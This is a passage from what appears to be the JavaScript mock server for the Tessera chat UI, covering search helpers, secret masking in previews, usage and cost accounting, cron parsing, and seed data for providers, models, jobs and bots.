  .replace(/\s+/g, ' ')
  .trim();

const searchWords = (query) => {
  const words = String(query ?? '').toLowerCase().match(/[\p{L}\p{N}_.-]{2,}|(?<![\p{L}\p{N}_.-])\d/gu) ?? [];
  return words.every((w) => w.length < 2) ? [] : words;
};
/** A word however it is written: "fuer" and "für", "cafe" and "Café" (store/search.rs `spelled`). */
const GERMAN = { ä: 'ae', ö: 'oe', ü: 'ue', ß: 'ss' }, ACCENTS = { a: 'àáâãäå', c: 'ç', e: 'èéêë', i: 'ìíîï', n: 'ñ', o: 'òóôõö', u: 'ùúûü', y: 'ýÿ' };
const spelledWord = (w) => w.replace(/[aou]e|ss|[^]/gu, (c) => {
  const short = Object.keys(GERMAN).find((k) => GERMAN[k] === c), plain = c.normalize('NFD')[0];
  if (short) return `(?:${c}|${short})`;
  const letter = ACCENTS[plain] ? `[${plain}${ACCENTS[plain]}]` : c.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  return GERMAN[c] ? `(?:${GERMAN[c]}|${letter})` : letter;
});
/** A digit beside a word is that number alone ("week 5"). `begins`: messages are found by how their words begin, notes and names by any part. */
const wordPattern = (w, begins, whole = w.length < 2) => `${begins || whole ? '(?<![\\p{L}\\p{N}])' : ''}${spelledWord(w)}${whole ? '(?![\\p{L}\\p{N}])' : ''}`;
const hasWord = (text, w, begins, whole) => new RegExp(wordPattern(w, begins, whole), 'iu').test(text);
/** The line that has the words, cut around the first, the words in «…» (store/search.rs `cut`). */
function markedLine(text, words, begins, whole = () => undefined) {
  const any = new RegExp(words.map((w) => wordPattern(w, begins, whole(w))).join('|'), 'giu');
  const line = text.split('\n').find((l) => words.every((w) => hasWord(l, w, begins, whole(w)))) ?? text.split('\n').find((l) => l.search(any) >= 0) ?? '';
  const at = Math.max(0, line.search(any)), from = at > 60 ? line.lastIndexOf(' ', at - 40) + 1 : 0, end = Math.min(line.length, from + 240);
  return (from ? '…' : '') + line.slice(from, end).replace(any, '«$&»') + (end < line.length ? '…' : '');
}

const isCompletionCheck = entry => entry?.kind === 'user' && entry.author === 'harness' && textOf(entry.content).trimStart().startsWith('[Completion check]');
/** As the server sends an entry: never the check itself, and of the mark that ends it only that it is there. */
function withoutCompletion(entry, previous) {
  if (isCompletionCheck(entry)) return null;
  const end = { ...entry, content: [], author: 'harness:completion' };
  if (entry.author === 'harness:completion') return end;
  if (entry.kind !== 'assistant' || !isCompletionCheck(previous) || previous.seq + 1 !== entry.seq ||
      entry.content.some(part => part.type === 'tool_call' && part.name !== 'task')) return entry;
  const text = entry.content.filter(part => part.type === 'text').map(part => part.text).join('').trim();
  const ack = /[✓✔✅]/u.test(text) && !/[\r\n\u0085\u2028\u2029]/u.test(text) && /^(done|checked|ok|okay|acknowledged)?$/i.test(text.replace(/^[✓✔✅.!\s]+|[✓✔✅.!\s]+$/gu, ''));
  if (!ack) return entry;
  const content = entry.content.filter(part => part.type === 'tool_call');
  return content.length ? { ...entry, content } : end;
}
function computePreview(entries) {
  for (let i = entries.length - 1; i >= 0; i--) {
    const e = withoutCompletion(entries[i], entries[i - 1]);
    const t = e ? stripMarkdown(e.kind === 'user' ? veiled(entryText(e).replace(GOAL_SET, '')) : entryText(e)) : '';
    if (t) return truncate(t, 140);
  }
  return '';
}
/** security.rs `veiled`: a title or a preview says that something was typed there, neither what (also where it is left in the chat) nor by which name it is stored. */
const veiled = (text) => {
  for (const { value } of findTyped(text)) text = text.split(value).join('•••');
  for (const [re] of SETTINGS_KEY_FORMATS) text = text.replace(re, '•••');
  return veiledNames(text);
};
const veiledNames = (text) => text.replace(/\[removed: [^\]\n]+\]|\[a stored secret\]/g, '•••').replace(/\$([A-Z_][A-Z0-9_]*)/g, (all, v) => [...state.secrets].some(([name, s]) => name === v || Object.keys(s.fields ?? {}).some((f) => `${name}_${f.toUpperCase()}` === v)) ? '•••' : all);
function titleFrom(text) {
  const words = stripMarkdown(veiled(text)).split(/\s+/).filter(Boolean);
  const t = words.slice(0, 6).join(' ') + (words.length > 6 ? '…' : '');
  return truncate(t, 60) || 'New session';
}
function entryTokens(e) {
  switch (e.kind) {
    case 'user': return tok(textOf(e.content)) + 8;
    case 'tool_result': return tok(textOf(e.content)) + 10;
    case 'assistant':
      return e.content.reduce((n, p) => n + tok(p.type === 'tool_call' ? JSON.stringify(p.arguments) : p.text), 12);
    default: return 0;
  }
}
const zeroUsage = () => ({ input: 0, output: 0, cache_read: 0, cache_write: 0 });
function addUsage(into, u) {
  for (const k of ['input', 'output', 'cache_read', 'cache_write']) into[k] += u[k] || 0;
  // Cost is optional: only known-price models have it (local models never do).
  if (typeof u.cost_usd === 'number') into.cost_usd = Math.round(((into.cost_usd ?? 0) + u.cost_usd) * 1e6) / 1e6;
  return into;
}
// Like engine/usage.rs: Tessera-run bridged helpers contribute to their
// chat's counter. Claude Code's own Agent is already in its parent's usage.
function addSessionUsage(rec, usage) {
  addUsage(rec.info.usage, usage);
  const parent = rec.bridgedHelper && state.sessions.get(rec.info.parent_id);
  if (parent) { addUsage(parent.info.usage, usage); emitSession(parent); }
}
/** $ per million tokens (input, output, cache read, cache write) for the cloud providers; local models: none. */
const PRICES = { anthropic: [3, 15, 0.3, 3.75], 'openai-codex': [1.25, 10, 0.125, 0], openai: [1.25, 10, 0.125, 0], openrouter: [0.8, 4, 0.08, 0] };
function stepUsage(ctxTokens, outTokens, model) {
  const cached = Math.max(0, ctxTokens - randInt(300, 1500));
  const u = { input: Math.max(40, ctxTokens - cached), output: outTokens, cache_read: cached, cache_write: randInt(150, 1200) };
  const price = PRICES[model?.provider];
  if (price) u.cost_usd = Math.round(((u.input * price[0] + u.output * price[1] + u.cache_read * price[2] + u.cache_write * price[3]) / 1e6) * 1e6) / 1e6;
  return u;
}
function recalc(entries, window) {
  const usage = zeroUsage();
  let tokens = BASE_CONTEXT, compactions = 0;
  for (const e of entries) {
    if (e.kind === 'compaction') { tokens = e.tokens_after; compactions++; continue; }
    if (e.kind === 'assistant' && e.usage) addUsage(usage, e.usage);
    tokens += entryTokens(e);
  }
  return {
    usage,
    context: { tokens: Math.min(tokens, window), window, compactions },
    last_seq: entries.at(-1)?.seq ?? 0,
    preview: computePreview(entries),
  };
}
function setModelSize(p, sizes, fits, why) {
  const provider = String(need(p, 'provider')).trim(), model = String(need(p, 'model')).trim();
  if (!provider || !model || provider.includes('/')) throw badRequest('name the model as a provider id and a model id');
  if (p.tokens != null && !fits(p.tokens)) throw badRequest(why);
  if (p.tokens == null) sizes.delete(`${provider}/${model}`);
  else sizes.set(`${provider}/${model}`, p.tokens);
  refreshWindows();
  broadcast({ type: 'providers_changed' });
  return null;
}
/** engine/fit.rs refresh_windows: open chats follow a model's window or a setting. */
function refreshWindows() {
  for (const rec of state.sessions.values()) {
    const window = windowFor(rec.info.model);
    if (rec.info.context.window === window) continue;
    rec.info.context.window = window;
    emitSession(rec);
  }
}
/**
 * engine/fit.rs, a chat switched to another model: its window at once, estimated anew, "summarized" from
 * zero. Too long for a model on an own server: after `state.fitDelay` it makes room (`context.preparing`)
 * and is ready for the next message; another switch drops that.
 */
function modelMoved(rec) {
  const c = rec.info.context;
  clearTimeout(rec.fitTimer);
  delete c.preparing;
  c.window = windowFor(rec.info.model);
  c.tokens = rec.mockTokens ?? recalc(rec.entries, Infinity).context.tokens;
  c.source = 'estimated';
  c.compactions = 0;
  const prov = state.providers.find((x) => x.id === rec.info.model.provider);
  if (!prov || !ownServer(prov) || c.tokens < c.window * 0.8) return;
  rec.fitTimer = setTimeout(() => {
    c.preparing = true;
    emitSession(rec);
    rec.fitTimer = setTimeout(() => {
      delete c.preparing;
      c.tokens = Math.round(c.window * 0.22);
      c.source = 'prepared';
      emitSession(rec);
    }, state.fitTook);
  }, state.fitDelay);
}
function windowFor(ref, providers = state.providers) {
  const prov = providers.find((p) => p.id === ref?.provider), m = prov?.models.find((x) => x.id === ref?.model);
  if (!m) return 128_000;
  return prov.kind === 'claude_code' ? m.context_window : roomOf(prov, m, typeof state === 'undefined' ? undefined : state.modelRooms.get(`${prov.id}/${m.id}`)).tokens;
}
function lastDailyAt(t, h, m) {
  const d = new Date(t); d.setHours(h, m, 0, 0);
  return d.getTime() > t ? d.getTime() - DAY : d.getTime();
}
function nextDailyAt(t, h, m) {
  const d = new Date(t); d.setHours(h, m, 0, 0);
  return d.getTime() <= t ? d.getTime() + DAY : d.getTime();
}
/** Day-of-week cron field (`*`, `1-5`, `1,3,5`, `0`/`7` = Sunday) → Set of JS weekdays, or null for "any". */
function cronDays(field) {
  if (!field || field === '*' || field === '?') return null;
  const days = new Set();
  for (const part of field.split(',')) {
    const m = part.match(/^(\d)(?:-(\d))?$/);
    if (!m) return null;
    for (let d = Number(m[1]); d <= Number(m[2] ?? m[1]); d++) days.add(d % 7);
  }
  return days.size ? days : null;
}
/** Most recent h:m at or before `t` that falls on one of `days` (null = any day). */
function lastRunAt(t, h, m, days = null) {
  let r = lastDailyAt(t, h, m);
  for (let i = 0; i < 7 && days && !days.has(new Date(r).getDay()); i++) r = lastDailyAt(r - 1, h, m);
  return r;
}
/** Rough next-run computation: `@every Nu`, `@hourly`, `@daily`, and simple 5/6-field cron. null = invalid. */
function nextRun(schedule, from = now()) {
  const s = String(schedule ?? '').trim();
  const every = s.match(/^@every\s+(\d+)\s*(s|m|h|d)$/i);
  if (every) return from + Number(every[1]) * { s: 1000, m: MIN, h: HOUR, d: DAY }[every[2].toLowerCase()];
  if (s === '@hourly') return Math.ceil((from + 1) / HOUR) * HOUR;
  if (s === '@daily' || s === '@midnight') return nextDailyAt(from, 0, 0);
  const once = onceAt(s);
  if (once) return !LEGACY_REMINDERS && once > from ? once : null;
  const f = s.split(/\s+/);
  if (f.length !== 5 && f.length !== 6) return null;
  const [mi, hr, dom, mon, dow] = f.length === 6 ? f.slice(1) : f;
  // Fields as the server reads them (crates/core/src/jobs.rs): out of range or unknown, it refuses the schedule.
  const last = !LEGACY_REMINDERS && /(^|,)L(,|$)/i.test(dom);
  const minutes = cronField(mi, 0, 59), hours = cronField(hr, 0, 23), months = cronField(mon, 1, 12, MONTHS), days = cronField(dow, 0, 7, DAYS);
  const dates = last && /^L$/i.test(dom) ? new Set() : cronField(last ? dom.split(',').filter((d) => !/^L$/i.test(d)).join(',') : dom, 1, 31);
  if (!minutes || !hours || !dates || !months || !days) return null;
  if (days.has(7)) days.add(0);
  const any = (field) => field === '*' || field === '?';
  const day = new Date(from); day.setHours(0, 0, 0, 0);
  for (let i = 0; i < 366 * 5; i++, day.setDate(day.getDate() + 1)) {
    const [y, m, d] = [day.getFullYear(), day.getMonth(), day.getDate()];
    const onDate = dates.has(d) || (last && d === new Date(y, m + 1, 0).getDate()), onDay = days.has(day.getDay());
    if (!months.has(m + 1) || !(any(dom) ? any(dow) || onDay : any(dow) ? onDate : onDate || onDay)) continue;
    for (const h of [...hours].sort((a, b) => a - b)) for (const min of [...minutes].sort((a, b) => a - b)) {
      const at = new Date(y, m, d, h, min).getTime();
      if (at > from) return at;
    }
  }
  return null;
}
const MONTHS = ['jan', 'feb', 'mar', 'apr', 'may', 'jun', 'jul', 'aug', 'sep', 'oct', 'nov', 'dec'], DAYS = ['sun', 'mon', 'tue', 'wed', 'thu', 'fri', 'sat'];
/** `@once 2026-12-24 12:00` → when that is. */
function onceAt(schedule) {
  const m = /^@once (\d{4})-(\d\d)-(\d\d) (\d\d?):(\d\d)$/.exec(String(schedule ?? '').trim());
  return m ? new Date(m[1], m[2] - 1, m[3], m[4], m[5]).getTime() : null;
}
function cronField(field, lo, hi, names = []) {
  const one = (v) => names.includes(v.toLowerCase()) ? names.indexOf(v.toLowerCase()) + (lo || 0) : /^\d+$/.test(v) ? Number(v) : NaN;
  const out = new Set();
  for (const part of String(field).split(',')) {
    const [range, step = '1'] = part.split('/');
    const [a, b = part.includes('/') ? hi : a] = range === '*' || range === '?' ? [lo, hi] : range.split('-').map(one);
    if (!(a >= lo && b <= hi && a <= b && /^[1-9]\d*$/.test(step))) return null;
    for (let v = a; v <= b; v += Number(step)) out.add(v);
  }
  return out;
}
function mulberry32(a) {
  return () => {
    a = (a + 0x6d2b79f5) | 0;
    let t = Math.imul(a ^ (a >>> 15), 1 | a);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

// ─── seed: fake filesystem (list_dir, create_dir) ───────────────────────────
const FS_FILES = [
  'projects/tessera/Cargo.toml', 'projects/tessera/Cargo.lock', 'projects/tessera/README.md',
  'projects/tessera/rust-toolchain.toml', 'projects/tessera/.gitignore',
  'projects/tessera/.tessera/skills/tessera-proto/SKILL.md',
  'projects/tessera/crates/core/Cargo.toml', 'projects/tessera/crates/core/src/lib.rs',
  'projects/tessera/crates/core/src/agent.rs', 'projects/tessera/crates/core/src/store.rs',
  'projects/tessera/crates/core/src/compaction.rs', 'projects/tessera/crates/core/src/provider/client.rs',
  'projects/tessera/crates/core/migrations/0001_init.sql',
  'projects/tessera/crates/proto/Cargo.toml', 'projects/tessera/crates/proto/src/lib.rs',
  'projects/tessera/crates/server/Cargo.toml', 'projects/tessera/crates/server/src/main.rs',
  'projects/tessera/crates/server/src/ws.rs', 'projects/tessera/crates/server/src/pair.rs',
  'projects/tessera/crates/client/Cargo.toml', 'projects/tessera/crates/client/src/lib.rs',
  'projects/tessera/crates/client/src/reconnect.rs',
  'projects/tessera/crates/cli/Cargo.toml', 'projects/tessera/crates/cli/src/main.rs',
  'projects/tessera/apps/tessera/ui/package.json', 'projects/tessera/apps/tessera/ui/vite.config.ts',
  'projects/tessera/apps/tessera/ui/index.html', 'projects/tessera/apps/tessera/ui/tsconfig.json',
  'projects/tessera/apps/tessera/ui/src/main.tsx', 'projects/tessera/apps/tessera/ui/dev/mock-server.mjs',
  'projects/tessera/docs/PROTOCOL.md', 'projects/tessera/docs/ARCHITECTURE.md',
  'projects/website/package.json', 'projects/website/astro.config.mjs', 'projects/website/src/pages/index.astro',
  'projects/notes/inbox.md', 'projects/notes/rfc9110-caching.md', 'projects/notes/context-compaction.md',
  'Documents/reading-list.md', 'Documents/invoice-2026-08.pdf',
  'Downloads/android-studio-2026.1.2-linux.tar.gz', 'Downloads/fold-screenshot.png',
  '.config/tessera/config.toml', '.config/tessera/skills/rust-release/SKILL.md',
  '.config/tessera/skills/commit-message/SKILL.md', '.bashrc',
];
const FS_DIRS = ['projects/tessera/target', 'Documents/archive'];
const FS = (() => {
  const tree = new Map(); // dir -> Map(name -> is_dir)
  const ensureDir = (dir) => {
    if (tree.has(dir)) return;
    tree.set(dir, new Map());
    if (dir === '/') return;
    const parent = path.posix.dirname(dir);
    ensureDir(parent);
    tree.get(parent).set(path.posix.basename(dir), true);
  };
  for (const f of FS_FILES) {
    const abs = path.posix.join(HOME, f), dir = path.posix.dirname(abs);
    ensureDir(dir);
    tree.get(dir).set(path.posix.basename(abs), false);
  }
  for (const d of FS_DIRS) ensureDir(path.posix.join(HOME, d));
  return tree;
})();

// ─── seed: providers, jobs, memory, skills, devices ─────────────────────────
// Reasoning modes, mirroring crates/core/src/thinking.rs (labels and hints are provider-native).
const THINK_TEXT = {
  auto: ['Server default', 'As your server is set up'],
  off: ['Off', 'Answer directly, no reasoning; fastest'],
  minimal: ['Minimal', 'A very short think before answering'],
  low: ['Low', 'Quick, light reasoning'],
  medium: ['Medium', 'Balanced speed and depth'],
  high: ['High', 'Thorough reasoning for hard problems'],
  xhigh: ['Extra high', 'Very thorough; best for hard, many-step work'],
  max: ['Max', 'Maximum depth; slowest and most expensive'],
};
const THINK_ORDER = ['auto', 'off', 'minimal', 'low', 'medium', 'high', 'xhigh', 'max'];
const topt = (level, label, hint) => ({ level, label: label ?? THINK_TEXT[level][0], hint: hint ?? THINK_TEXT[level][1] });
const tlist = (...levels) => levels.map((l) => topt(l));
/** Known families → [options, default]. */
function thinkingFor(provider, id) {
  const m = id.toLowerCase();
  if (m.startsWith('qwen')) {
    // llama.cpp chat template: enable_thinking + reasoning_effort in ('low','medium','xhigh'), default xhigh
    // (the server's own default is named on "Server default").
    return [[topt('auto', 'Server default', 'As your server is set up (Extra high)'), topt('off', 'Off', 'Thinking disabled; fastest'), topt('low'), topt('medium'), topt('xhigh')], 'auto'];
  }
  if (m.includes('opus-5-5')) return [tlist('low', 'medium', 'high', 'xhigh', 'max'), 'medium'];
  if (m.includes('sonnet-5-5')) return [tlist('off', 'low', 'medium', 'high', 'xhigh', 'max'), 'high'];
  if (m.includes('haiku')) return [[topt('off', 'Off', 'No extended thinking'), topt('low', 'Low', 'Short thinking budget (~4k tokens)'), topt('medium', 'Medium', 'Moderate thinking budget (~10k tokens)'), topt('high', 'High', 'Large thinking budget (~24k tokens)')], 'off'];
  if (m.startsWith('gpt-6')) return [tlist('off', 'low', 'medium', 'high', 'xhigh', 'max'), 'medium'];
  if (m.startsWith('gpt-5.')) return [tlist('off', 'low', 'medium', 'high', 'xhigh'), 'medium'];
  if (m.startsWith('gpt-oss')) return [tlist('auto', 'low', 'medium', 'high'), 'auto'];
  if (provider === 'openrouter' && /deepseek|kimi|glm|r1/.test(m)) return [tlist('auto', 'off', 'low', 'medium', 'high'), 'auto'];
  return [[], 'auto'];
}
/** window.rs `warning`: a window under 16,384 tokens is too small for Tessera; the server's own way to raise it. */
function contextWarning(server, tokens) {
  if (tokens >= 16384) return null;
  const name = { ollama: 'Ollama', lmstudio: 'LM Studio', llama: 'llama.cpp' }[server] ?? 'Ollama';
  const how = {
    ollama: 'To raise it: in the Ollama app open Settings and move "Context length" up to 32k or more (or start the server with OLLAMA_CONTEXT_LENGTH=32768), then let the model load again.',
    lmstudio: 'To raise it: in LM Studio load the model again with "Context Length" set to 32768 or more (in the model\'s load settings).',
    llama: 'To raise it: start llama-server with a larger window, for example -c 32768 (or set ctx-size in the model\'s preset).',
  }[server] ?? '';
  const n = tokens.toLocaleString('en-US');
  return `${name} runs this model with a window of ${n} tokens. That is too small for Tessera: its own instructions need about 5,000 and it works best with 16,000 or more. With less, the start of a long conversation is lost or the request fails. ${how}`;
}
const mkModel = (provider, id, name, context_window, max_output, reasoning, vision) => {
  const [thinking, default_thinking] = thinkingFor(provider, id);
  return { provider, id, name, context_window, max_output, reasoning: reasoning || thinking.length > 0, vision, thinking, default_thinking, fast: false };
};
/** ModelInfo.fast: the OpenAI Responses API and the ChatGPT/Codex backend offer priority processing. */
const FAST_KINDS = new Set(['openai_responses', 'openai_codex']);
function markFast(providers) {
  for (const prov of providers) for (const m of prov.models) if (!m.facts?.sources.fast) m.fast = FAST_KINDS.has(prov.kind);
  return providers;
}
// ── Small model mode (profiles.rs small_mode, engine/small.rs with_small_modes) ──
/** Sizes (billions: total, active) of ids that mislead, looked at first; then ones whose id gives none. */
const SIZES_FIRST = [['gpt-oss-20b', [21, 3.6]], ['gpt-oss-120b', [117, 5.1]], ['llama-4-scout', [109, 17]], ['llama-4-maverick', [400, 17]]];
const SIZES_KNOWN = [
  ['devstral', [24, 24]], ['mistral-small', [24, 24]], ['magistral-small', [24, 24]], ['glm-4.7-flash', [30, 3]],
  ['glm-4.5-air', [106, 12]], ['glm-4.5', [355, 32]], ['glm-4.6', [355, 32]], ['glm-4.7', [355, 32]], ['minimax', [230, 10]],
  ['kimi-k2', [1000, 32]], ['deepseek-coder-v2-lite', [16, 2.4]], ['deepseek', [671, 37]], ['phi-4', [14, 14]],
];
/** `27b` → 27 (profiles.rs billions). */
const billions = (t) => {
  if (!/^[\d.]+b$/.test(t)) return null;
  const n = Number(t.slice(0, -1));
  return Number.isNaN(n) ? null : n;
};
/** A model's size from its id (`qwen3-30b-a3b`, `llama3.1:8b`, `gemma-3n-e4b`, `mixtral-8x7b`) or the tables; null if unknown. */
function modelSize(modelId) {
  const id = modelId.toLowerCase();
  const known = (table) => table.find(([k]) => id.includes(k))?.[1];
  const first = known(SIZES_FIRST);
  if (first) return { total: first[0], active: first[1] };
  let total = null, active = null, n;
  for (const t of id.split(/[-_:/ @]/)) {
    if (t.startsWith('a') && (n = billions(t.slice(1))) != null) active ??= n;
    else if (t.startsWith('e') && (n = billions(t.slice(1))) != null) total ??= n;
    else if ((n = billions(t)) != null) total ??= n;
    else {
      const x = t.indexOf('x');
      const [k, m] = x > 0 ? [Number(t.slice(0, x)), billions(t.slice(x + 1))] : [NaN, null];
      if (!Number.isNaN(k) && m != null) { total ??= k * m; active ??= 2 * m; }
    }
  }
  if (total != null) return { total, active: Math.min(active ?? total, total) };
  const k = known(SIZES_KNOWN);
  return k ? { total: k[0], active: k[1] } : null;
}
/** Small: dense up to ~35B, or a MoE with up to ~12B active and not much more than 120B in all. */
const smallSize = (s) => s.total <= 36 || (s.active < s.total * 0.9 && s.active <= 12.5 && s.total <= 125);
/** web.rs internal_url (the usual ranges): this computer or the local network. */
function internalHost(baseUrl) {
  let host;
  try { host = new URL(baseUrl).hostname.toLowerCase().replace(/\.$/, ''); } catch { return true; }
  const v4 = /^(\d+)\.(\d+)\.\d+\.\d+$/.exec(host);
  if (v4) {
    const [a, b] = [+v4[1], +v4[2]];
    return a === 10 || a === 127 || a === 0 || a >= 224 || (a === 172 && b >= 16 && b < 32) || (a === 192 && b === 168)
      || (a === 169 && b === 254) || (a === 100 && b >= 64 && b < 128);
  }
  if (host.startsWith('[')) return /^\[(::1?\]|f[cd]|fe[89ab])/.test(host);
  return !host.includes('.') || ['.localhost', '.local', '.lan', '.internal', '.home.arpa', '.intranet'].some((s) => host.endsWith(s));
}
/** providers.rs own_server: a local OpenAI-compatible server (llama.cpp, Ollama, LM Studio…) on this computer or the LAN. */
const ownServer = (prov) =>
  prov.kind === 'openai_chat' && !prov.base_url.includes('openrouter.ai') && !prov.base_url.includes('api.openai.com') && internalHost(prov.base_url);
/** Whether new chats on a model start in small model mode: never Claude Code; Auto = known small, or the user's own server unless known large. */
function smallFor(mode, prov, modelId) {
  if (prov.kind === 'claude_code') return false;
  if (mode !== 'auto') return mode === 'on';
  const size = modelSize(modelId);
  return (!!size && smallSize(size)) || (ownServer(prov) && !(size && !smallSize(size)));
}
/** ModelInfo.small_mode (left out for auto) and .small (left out when false), as list_providers sends them. */
function markSmall(providers) {
  for (const prov of providers) {
    for (const m of prov.models) {
      const mode = state.smallModes.get(`${prov.id}/${m.id}`) ?? 'auto';
      if (mode === 'auto') delete m.small_mode;
      else m.small_mode = mode;
      if (smallFor(mode, prov, m.id)) m.small = true;
      else delete m.small;
    }
  }
  return providers;
}
/** ModelInfo.room (engine/fit.rs with_rooms): all of an own server's window, else at most 262,144, unless the user says. */
function roomOf(prov, m, set) {
  const automatic = ownServer(prov) ? m.context_window : Math.min(m.context_window, 262_144);
  return { automatic, tokens: set == null ? automatic : set === 0 ? m.context_window : Math.min(set, m.context_window) };
}
function markRoom(providers) {
  for (const prov of providers) {
    if (prov.kind === 'claude_code') continue;
    for (const m of prov.models) {
      const key = `${prov.id}/${m.id}`, set = state.modelRooms.get(key), reply = state.modelReplies.get(key);
      m.room = { ...roomOf(prov, m, set), ...(set == null ? {} : { set }) };
      if (ownServer(prov)) m.room.reply = { automatic: Math.min(Math.floor(m.context_window / 4), 131_072), ...(reply == null ? {} : { set: reply }) };
    }
  }
  return providers;
}
/** The supported level closest to `want` (ties go down; never silently off). Mirrors core::thinking::clamp. */
function clampThinking(want, options, def) {
  if (!options.length) return 'auto';
  if (options.some((o) => o.level === want)) return want;
  if (want === 'auto') return options.some((o) => o.level === def) ? def : options[0].level;
  const rank = (l) => THINK_ORDER.indexOf(l);
  let best = null, key = Infinity;
  for (const o of options) {
    if (o.level === 'auto' || o.level === 'off') continue;
    const k = Math.abs(rank(o.level) - rank(want)) * 2 + (rank(o.level) > rank(want) ? 1 : 0);
    if (k < key) { key = k; best = o.level; }
  }
  return best ?? options[0].level;
}
// Like the server (and Codex): Blue on this model, or on any of the provider's
// models when the catalog lists no programs for this one.
function mockDaybreak(ref) {
  const prov = state.providers.find((x) => x.id === ref?.provider);
  const m = prov?.models.find((x) => x.id === ref?.model);
  if (!m) return false;
  const blue = (x) => !!x.cyber_access_programs?.includes('daybreak_blue');
  return m.cyber_access_programs?.length ? blue(m) : prov.models.some(blue);
}
function modelInfo(ref, providers = state?.providers ?? []) {
  return providers.find((p) => p.id === ref?.provider)?.models.find((m) => m.id === ref?.model);
}
/** Snap a level to what `ref` supports (the server does this on every model change). */
function snapThinking(want, ref, providers) {
  const m = modelInfo(ref, providers);
  return m ? clampThinking(want ?? 'auto', m.thinking, m.default_thinking) : (want ?? 'auto');
}
/** A chat the user drives: the level picked in it is remembered for its model (ModelInfo.last_thinking). */
const userChat = (info) => info.kind === 'chat' && !info.parent_id;
/** Remember the level picked for a model, like the engine; other devices refresh their model lists. */
function rememberThinking(ref, level) {
  const m = modelInfo(ref);
  if (!m || m.last_thinking === level) return;
  m.last_thinking = level;
  broadcast({ type: 'providers_changed' });
}
function seedProviders() {
  return [
    {
      id: 'openai-codex', name: 'ChatGPT (Codex)', kind: 'openai_codex', base_url: 'https://chatgpt.com/backend-api/codex',
      authenticated: false, auth: 'oauth',
      models: [
        mkModel('openai-codex', 'gpt-6', 'GPT-6', 1_000_000, 128_000, true, true),
        mkModel('openai-codex', 'gpt-5.5', 'GPT-5.5', 400_000, 128_000, true, true),
      ],
    },
    {
      id: 'anthropic', name: 'Anthropic', kind: 'anthropic', base_url: 'https://api.anthropic.com',
      authenticated: true, auth: 'api_key',
      models: [
        mkModel('anthropic', 'claude-opus-5-5', 'Claude Opus 5.5', 1_000_000, 128_000, true, true),
        mkModel('anthropic', 'claude-sonnet-5-5', 'Claude Sonnet 5.5', 1_000_000, 64_000, true, true),
        mkModel('anthropic', 'claude-haiku-5', 'Claude Haiku 5', 200_000, 32_000, true, true),
      ],
    },
    {
      id: 'local', name: 'llama.cpp (local)', kind: 'openai_chat', base_url: 'http://192.168.1.20:8080/v1',
      authenticated: true, auth: 'none',
      models: [
        mkModel('local', 'qwen3-32b', 'Qwen3 32B', 131_072, 32_768, true, false),
        mkModel('local', 'gemma-4-12b', 'Gemma 4 12B', 131_072, 8_192, false, true),
      ],
    },
    {
      id: 'openrouter', name: 'OpenRouter', kind: 'openai_chat', base_url: 'https://openrouter.ai/api/v1',
      authenticated: true, auth: 'api_key',
      models: [
        mkModel('openrouter', 'deepseek/deepseek-v3.2', 'DeepSeek V3.2', 163_840, 65_536, true, false),
        mkModel('openrouter', 'mistralai/mistral-small-3.2', 'Mistral Small 3.2', 131_072, 16_384, false, true),
      ],
    },
  ];
}
function inventModels(id, kind) {
  if (kind === 'anthropic') return [mkModel(id, 'claude-opus-5-5', 'Claude Opus 5.5', 1_000_000, 128_000, true, true), mkModel(id, 'claude-sonnet-5-5', 'Claude Sonnet 5.5', 1_000_000, 64_000, true, true)];
  if (kind === 'openai_chat') return [mkModel(id, 'llama-4-scout-17b', 'Llama 4 Scout 17B', 131_072, 16_384, false, true), mkModel(id, 'mistral-small-3.2-24b', 'Mistral Small 3.2 24B', 131_072, 16_384, false, false)];
  return [mkModel(id, 'gpt-6', 'GPT-6', 1_000_000, 128_000, true, true), mkModel(id, 'gpt-5.5', 'GPT-5.5', 400_000, 128_000, true, true)];
}

const JOB_SESSION_ID = 'ses_c47a2e9b1f03';
const AUDIT_PROMPT = 'Run `cargo audit` and `npm audit --omit=dev` for the Tessera workspace. Summarize new advisories, open a branch with safe version bumps if any exist, and report anything that needs a human.';
function seedJobs(t0) {
  const last = lastDailyAt(t0, 3, 0);
  return [
    {
      id: 'job_5e1a9c3f', name: 'Nightly dependency audit', schedule: '0 3 * * *', prompt: AUDIT_PROMPT,
      cwd: `${HOME}/projects/tessera`, model: { provider: 'anthropic', model: 'claude-haiku-5' }, enabled: true,
      permission: 'auto', last_run: last, next_run: last + DAY, last_session: JOB_SESSION_ID, last_status: 'ok',
    },
    {
      id: 'job_b27d04e8', name: 'Inbox triage', schedule: '@every 30m',
      prompt: 'Read ~/projects/notes/inbox.md, file each new item into the matching project note, and flag anything that looks urgent.',
      cwd: `${HOME}/projects/notes`, model: { provider: 'local', model: 'qwen3-32b' }, enabled: true,
      permission: 'read_only', last_run: t0 - 22 * MIN, next_run: t0 + 8 * MIN, last_status: 'error',
    },
    // bot duties
    {
      id: BRIEFING_JOB_ID, name: 'Morning briefing', schedule: '0 8 * * 1-5', prompt: BRIEFING_PROMPT,
      cwd: HOME, enabled: true, permission: 'default', bot_id: NOVA,
      last_run: briefingRunAt(t0), next_run: nextRun('0 8 * * 1-5', t0), last_session: BRIEFING_SESSION_ID, last_status: 'ok',
    },
    {
      id: 'job_7c2b9e04', name: 'Weekly research digest', schedule: '0 9 * * 1',
      prompt: "Put together this week's research digest: notable releases, papers and write-ups on agent harnesses, local models and multi-agent tooling. Pick the five that matter most for Tessera, one line each, with links.",
      cwd: HOME, enabled: true, permission: 'read_only', bot_id: SCOUT, next_run: nextRun('0 9 * * 1', t0),
    },
  ];
}
const briefingRunAt = (t0) => lastRunAt(t0, 8, 0, cronDays('1-5'));

// ─── seed: bots ─────────────────────────────────────────────────────────────
const NOVA = 'bot_nova01', FORGE = 'bot_forge1', SCOUT = 'bot_scout1';
const BRIEFING_JOB_ID = 'job_3d8e1f6a';
const BRIEFING_SESSION_ID = 'ses_2f8a6c1e9d47';
const BRIEFING_PROMPT = "Brief me on today's calendar, anything urgent in my inbox, and the news I follow.";
function seedBots(t0) {
  return [
    {
      id: NOVA, name: 'Nova', handle: 'nova', avatar: '🌙', color: '#a48bff',
      role: 'Personal assistant, plans your day, email, reminders',
      personality: 'Warm, upbeat and concise. Leads with the answer, suggests one next step, never lectures. Plain language, British spelling.',
      instructions: [
        '- Keep my calendar realistic: at most two deep-work blocks a day, and protect them',
